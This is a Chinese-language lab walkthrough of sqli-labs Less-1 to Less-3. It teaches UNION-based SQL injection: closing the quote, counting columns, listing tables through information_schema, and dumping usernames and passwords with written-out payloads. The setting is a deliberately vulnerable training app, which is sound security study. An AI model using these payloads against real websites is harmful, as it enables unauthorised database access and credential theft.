# [sqli-labs Less-1~3] 联合查询注入

## 适用条件

满足以下条件即可尝试 UNION 联合注入：

1. **语法可闭合**：如输入 `')` 后页面恢复正常，不再持续报错。
2. **字段数可探测**：能用 `order by` 确定列数，保证 union 前后字段数一致。
3. **原查询结果可控**：传入 `-1` 等让原查询返回空，避免占用回显位。
4. **页面有回显位**：union 查询的结果能显示在页面上。

一句话：**语法可闭合、可探测列数、存在回显 → 支持 UNION 联合注入。**

## 环境准备

- phpStudy 中启用 PHP 5.6.x，新建站点，根目录指向 sqli-labs。
- 先访问 `sql-connections/setup-db.php`，确认初始化成功。
- 进入 `Less-1/?id=1` 开始测试。

## 通用流程

以下以单引号字符型（Less-1）为例；Less-2 去掉引号，Less-3 把 `'` 换成 `')`，其余步骤相同。

### 1. 闭合并让原查询为空

```sql
?id=-1' union select 1,2,3--+
```

- 原 SQL 形如 `WHERE id='$id'`；`-1` 让原查询为空，确保 union 结果能显示。
- `'` 闭合前面的引号；`--+` 注释后续 SQL（URL 中 `+` 解码为空格，也可用 `%20`）。
- 页面回显 `2,3`，说明第 2、3 列是回显位。

### 2. 判断字段数

```sql
?id=1' order by 3--+
?id=1' order by 4--+
```

- 递增序号，报错前的最大序号就是字段数；本题为 3 列。
- Less-2 中 `order by 4` 会报 `Unknown column '4' in 'order clause'`，同样能确认 3 列。

### 3. 获取版本与当前库名

```sql
?id=-1' union select 1,@@version,database()--+
```

- `@@version` 返回 MySQL 版本，`database()` 返回当前数据库名（security）。

### 4. 获取表名

```sql
?id=-1' union select 1,2,group_concat(table_name) from information_schema.tables where table_schema='security'--+
```

- `information_schema.tables` 保存所有表的元数据，`group_concat()` 合并多行表名。
- 得到 `emails,referers,uagents,users`，其中 `users` 通常存放账号数据。

### 5. 获取列名

```sql
?id=-1' union select 1,2,group_concat(column_name) from information_schema.columns where table_name='users' and table_schema='security'--+
```

- 得到 `id,username,password`。

### 6. 获取数据

```sql
?id=-1' union select 1,2,group_concat(username,'~',password) from security.users--+
```

- 用 `~` 拼接用户名和密码，便于区分字段。

## 三关闭合差异

| 关卡 | 原 SQL 形式 | 闭合方式 | 入口 payload |
| :--: | --- | :--: | --- |
| Less-1 | `WHERE id='$id'` | `'` | `?id=-1' union select 1,2,3--+` |
| Less-2 | `WHERE id=$id` | 无 | `?id=-1 union select 1,2,3--+` |
| Less-3 | `WHERE id=('$id')` | `')` | `?id=-1') union select 1,2,3--+` |

- **Less-1 字符型**：先用 `'` 闭合，再按上面的通用流程取数据。
- **Less-2 整型**：参数没有引号包裹，先用 `?id=1 and 1=1` / `?id=1 and 1=2` 判断真假回显，再直接 union。
- **Less-3 括号闭合**：原 SQL 外层还有括号，用 `')` 同时闭合单引号和右括号；先用 `?id=1') and 1=1--+` 和 `?id=1') and 1=2--+` 确认闭合，再用 `?id=1') order by 3--+` 确认列数。
- 三关数据库均为 `security`，表为 `emails,referers,uagents,users`，`users` 的列为 `id,username,password`。

## 扩展：查询所有数据库名

```sql
union select 1,group_concat(schema_name),3 from information_schema.schemata-- -
```

- `information_schema.schemata` 保存所有数据库的元数据，`schema_name` 是数据库名字段。
- 示例按 3 列构造，实际要与当前查询的字段数一致。
- `-- -` 用于注释后续 SQL，也可用 `--+` 或 `#`（URL 中需编码为 `%23`）。
- 对比：`database()` 只返回当前库名；查表和列继续用 `information_schema.tables` / `columns`。
